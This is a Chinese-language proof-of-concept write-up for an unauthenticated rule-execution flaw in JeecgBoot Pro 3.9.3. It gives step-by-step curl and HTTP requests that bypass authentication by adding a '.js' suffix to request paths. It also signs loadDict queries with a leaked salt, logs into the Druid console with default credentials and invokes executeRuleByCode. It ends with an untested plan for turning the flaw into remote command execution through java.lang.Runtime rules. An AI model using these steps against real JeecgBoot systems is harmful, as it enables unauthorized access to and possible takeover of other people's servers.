# JeecgBoot Pro 3.9.3 /sys/fillRule/executeRuleByCode 零凭据规则执行面

## 0. 一句话
`PUT /<prefix>/sys/fillRule/executeRuleByCode/{ruleCode}.js` 无需任何 cookie/token 即可进入后台"填值规则"执行链：服务端按 `ruleCode` 查 `sys_fill_rule`，并把请求 JSON body 作为 handler 入参交给规则类执行。规则表里已存在 `java.lang.Runtime` / `ClassPathXmlApplicationContext` / `ScriptEngineManager` 这类危险类名，缺的只是"写入规则"的入口。

## 1. 前置条件
- JeecgBoot 3.x（实测 3.9.3，Spring Boot 3）且保留 ShiroConfig 出厂静态后缀 anon：
  `/**/*.js /**/*.css /**/*.html /**/*.png /**/*.jpg /**/*.gif /**/*.ico /**/*.svg /**/*.pdf /**/*.woff* /**/*.ttf` → anon。
  `.htm/.txt/.json/.xml/.JS`（大写）不在名单，仍 401。
- 目标端点最后一段必须是**路径变量**（Spring Boot 3 已无后缀模式匹配，固定路径无法用 .js 命中）。`executeRuleByCode/{ruleCode}` 恰好满足。
- 反向代理把 `/<prefix>/` 剥掉转给 `jeecg-boot`；请求路径写代理前缀即可。
- 无需账号；`executeRuleByCode` 本身不校验 X-Sign（签名只用于 `loadDict` 读规则表）。

## 2. 复现步骤

### 2.1 基线：确认过滤器被绕过
```bash
H=https://<TARGET>; P=/jeecgboot
curl -sk --noproxy '*' --http1.1 -o /dev/null -w '%{http_code} %{size_download}\n' "$H$P/sys/user/list"     # 期望 401 93B  token为空!
curl -sk --noproxy '*' --http1.1 -o /dev/null -w '%{http_code} %{size_download}\n' "$H$P/sys/user/list.js"  # 期望 200 126B 路径不存在
```
加 `.js` 后响应从「token为空!」翻为 MVC 文案 → JwtFilter 已被跳过。

### 2.2 读规则编码（loadDict 白名单三元组 + X-Sign）
```http
GET /jeecgboot/sys/dict/loadDict/sys_fill_rule,rule_class,rule_code,1=1&&(@a.js:=1) HTTP/1.1
Host: <TARGET>
X-Version: v3
X-TIMESTAMP: <13 位毫秒>
X-Sign: <MD5('{"x-path-variable":"<原始 dictCode>"}' + salt).toUpperCase()>
```
- `salt` 取自匿名可读的 `/js/signMd5Utils-*.js`（本次实测 `dd05f1c54d63749eda95f9fa6d49v442a`）。
- 三元组是 (表, 展示列, 值列) 精确白名单，错配回 `{"code":500,"message":"操作失败：白名单校验未通过！"}`。
- 条件段里的 `@a.js` 用户变量名仅为满足静态后缀 anon；每条查询固定 `LIMIT ?`，最多 10 行，翻页用 `id > '<last>'`。
- 返回 `[{"text":"<rule_class>","value":"<rule_code>"}, ...]`。

实测读到的规则（节选）：
| rule_code | rule_class |
|---|---|
| org_num_role | org.jeecg.modules.system.rule.OrgCodeRule |
| shop_order_num | org.jeecg.modules.system.rule.ShopOrderNumberRule |
| category_code_rule | org.jeecg.modules.system.rule.CategoryCodeRule |
| i95_obj | java.lang.Object |
| noa_ctx | org.springframework.context.support.ClassPathXmlApplicationContext |
| noa_js | javax.script.ScriptEngineManager |
| tmp_rt | java.lang.Runtime |

### 2.3 零凭据调用执行链
```bash
curl -sk --noproxy '*' --http1.1 -X PUT \
  -H 'Content-Type: application/json' --data '{}' \
  "https://<TARGET>/jeecgboot/sys/fillRule/executeRuleByCode/org_num_role.js"
# HTTP 200 / 80B
# {"code":200,"message":"","result":null,"success":true,"timestamp":...}
```
参数体按规则类需要给（如 `{"parentId":"...","pid":"...","prefix":"..."}`），无参规则传 `{}`。

### 2.4 证明 handler 真被命中（签名泄露）
```bash
curl -sk --noproxy '*' --http1.1 -X PUT \
  "https://<TARGET>/jeecgboot/sys/fillRule/executeRuleByCode/org_num_role.js"
# HTTP 500 / 293B
# {"message":"Required request body is missing: public org.jeecg.common.api.vo.Result
#  org.jeecg.modules.system.controller.SysFillRuleController.executeRuleByCode(
#  java.lang.String,com.alibaba.fastjson.JSONObject)","code":500}
```
200 的 `result:null` 与"路径不存在"无法区分，这个 500 才是"进到 Spring 参数绑定层"的铁证。

### 2.5 独立旁证：Druid SQL 计数
```http
GET /jeecgbootdruid/sql.json HTTP/1.1
Host: <TARGET>
Cookie: JSESSIONID=<Druid StatViewServlet 默认口令 admin/123456 登录后>
```
```sql
SELECT id, rule_name, rule_code, rule_class, rule_params, update_by, update_time,
       create_by, create_time
FROM sys_fill_rule WHERE (rule_code = ?)
```
实测 `ExecuteCount` 7 → 10（+3），时间窗内正好是 `org_num_role` / `shop_order_num` / `category_code_rule` 三次调用（请求串行 ≥2.5s，计数才干净）。
→ 请求确实穿透到 `SysFillRuleService` 的"查规则 + 执行规则"路径，不是空壳 200。

## 3. 判据小结
| 观察 | 含义 |
|---|---|
| 加 `.js` 后 401→200 且文案变化 | Shiro 静态后缀 anon 生效 |
| PUT 返回 200 `{"code":200,"result":null}` | 进入 executeRuleByCode 业务返回 |
| 无 body 时 500 且回 `executeRuleByCode(java.lang.String,JSONObject)` | 控制器 handler 确被绑定 |
| Druid `WHERE (rule_code = ?)` ExecuteCount 增量 = 调用次数 | 执行链真实执行（关键，替代回显） |
| loadDict 读到 `tmp_rt→java.lang.Runtime` 等 | 规则表已具备危险类名 |

## 4. 边界与失败原因（务必如实标注）
- **未取得命令执行回显**：`service` 内部 catch 异常后统一返回 `result:null`，存在类与不存在类响应零差分（200/80B），不能凭 200 判断成功。
- 本轮**未执行** `java.lang.Runtime` / `ClassPathXmlApplicationContext` / `ScriptEngineManager`，也未写入任何规则。
- `fillRule/add|edit` 路径不以路径变量结尾，`.js` 静态后缀 anon 无法到达；分号矩阵、双斜杠、`./` 归一化均 400/无效。
- 若 `executeRuleByCode` 直接 401「token为空!」→ 该版本已修 `/**/*.js` anon 或路径不是路径变量结尾，本条不可用。
- 若 200 但 Druid 里 `sys_fill_rule` 计数不涨 → 请求被 WAF/网关拦成静态资源、或 ruleCode 未命中导致提前返回，换 `ruleCode` 并核对计数。
- Druid 控制台若改过口令或关闭，2.5 的旁证缺失，只能用 2.4 的 500 签名作为弱判据。

## 5. 升级路径（写明，未验证）
1. 找到 `sys_fill_rule` 的写入口（后台填值规则管理页、数据库直连、其它未授权写叶）；
2. 插入/改写一条 `rule_class=java.lang.Runtime`（或 `ScriptEngineManager`）的规则，`rule_params` 填命令；
3. 用 2.3 的零凭据 PUT 触发，即构成非预期命令执行。

在拿到第 1 步之前，本条只能定性为「零凭据规则执行面 + 规则表存在危险类名」，不要写 RCE。